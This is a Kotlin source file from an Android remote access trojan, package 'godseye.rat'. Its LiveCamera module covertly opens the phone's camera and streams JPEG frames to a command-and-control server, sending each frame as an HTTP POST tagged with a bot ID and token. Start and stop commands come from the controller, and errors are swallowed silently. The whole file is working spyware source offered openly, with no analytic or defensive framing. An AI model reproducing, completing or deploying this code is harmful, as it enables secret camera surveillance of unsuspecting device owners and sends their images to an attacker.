package com.godseye.rat

import android.annotation.SuppressLint
import android.content.Context
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Handler
import android.os.HandlerThread
import org.json.JSONObject
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.Base64
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Streams JPEG frames from Camera2 to the C2 server via HTTP POST.
 * C2 receives frames as individual POSTs to /api/bot/frame.
 * Start/stop controlled by cmd "cam_stream_start" / "cam_stream_stop".
 */
object LiveCamera {

    private val running   = AtomicBoolean(false)
    private var camThread : HandlerThread? = null
    private var camDevice : CameraDevice?  = null
    private var session   : CameraCaptureSession? = null
    private var reader    : ImageReader?   = null

    @SuppressLint("MissingPermission")
    fun start(ctx: Context, camIndex: Int = 0, fps: Int = 2): String {
        if (running.getAndSet(true)) return ok("cam_stream", "already_running")

        camThread = HandlerThread("ge-live-cam").also { it.start() }
        val handler = Handler(camThread!!.looper)

        val cm  = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val ids = cm.cameraIdList
        if (ids.isEmpty()) { running.set(false); return err("cam_stream", "no_cameras") }
        val id  = ids.getOrNull(camIndex) ?: ids[0]

        // Frame interval in ms
        val intervalMs = (1000L / fps.coerceIn(1, 5))

        reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2)
        reader!!.setOnImageAvailableListener({ ir ->
            val img = ir.acquireLatestImage() ?: return@setOnImageAvailableListener
            try {
                val buf = img.planes[0].buffer
                val bytes = ByteArray(buf.remaining())
                buf.get(bytes)
                postFrame(ctx, bytes, camIndex)
            } finally {
                img.close()
            }
        }, handler)

        try {
            cm.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(cam: CameraDevice) {
                    camDevice = cam
                    cam.createCaptureSession(listOf(reader!!.surface),
                        object : CameraCaptureSession.StateCallback() {
                            override fun onConfigured(s: CameraCaptureSession) {
                                session = s
                                val req = cam.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW).apply {
                                    addTarget(reader!!.surface)
                                    set(CaptureRequest.CONTROL_AF_MODE,
                                        CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE)
                                    set(CaptureRequest.JPEG_QUALITY, 60)
                                }.build()
                                // Repeating at ~fps using setRepeatingRequest
                                s.setRepeatingRequest(req, null, handler)
                            }
                            override fun onConfigureFailed(s: CameraCaptureSession) {
                                running.set(false)
                            }
                        }, handler)
                }
                override fun onDisconnected(cam: CameraDevice) { cam.close(); running.set(false) }
                override fun onError(cam: CameraDevice, e: Int)  { cam.close(); running.set(false) }
            }, handler)
        } catch (t: Throwable) {
            running.set(false)
            return err("cam_stream", t.message ?: "open_failed")
        }

        return ok("cam_stream_start", "cam=$camIndex fps=$fps")
    }

    fun stop(): String {
        running.set(false)
        try { session?.stopRepeating() } catch (_: Throwable) {}
        try { session?.close() }         catch (_: Throwable) {}
        try { camDevice?.close() }       catch (_: Throwable) {}
        try { reader?.close() }          catch (_: Throwable) {}
        try { camThread?.quitSafely() }  catch (_: Throwable) {}
        session = null; camDevice = null; reader = null; camThread = null
        return ok("cam_stream_stop", "stopped")
    }

    private fun postFrame(ctx: Context, jpeg: ByteArray, camIdx: Int) {
        if (!running.get()) return
        try {
            val conn = URL("${Config.httpBase()}/api/bot/frame").openConnection()
                       as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput      = true
            conn.connectTimeout = 3_000
            conn.readTimeout    = 3_000
            conn.setRequestProperty("Content-Type",    "image/jpeg")
            conn.setRequestProperty("X-Bot-Id",   Config.botId)
            conn.setRequestProperty("X-Token",    Config.tokenHash)
            conn.setRequestProperty("X-Cam",      camIdx.toString())
            conn.setRequestProperty("X-Ts",       System.currentTimeMillis().toString())
            val out: OutputStream = conn.outputStream
            out.write(jpeg)
            out.flush()
            conn.responseCode   // fire
            conn.disconnect()
        } catch (_: Throwable) {}
    }

    private fun ok(type: String, d: String)  =
        JSONObject().put("type", type).put("status", "ok").put("detail", d).toString()
    private fun err(type: String, m: String) =
        JSONObject().put("type", type).put("error", m).toString()
}
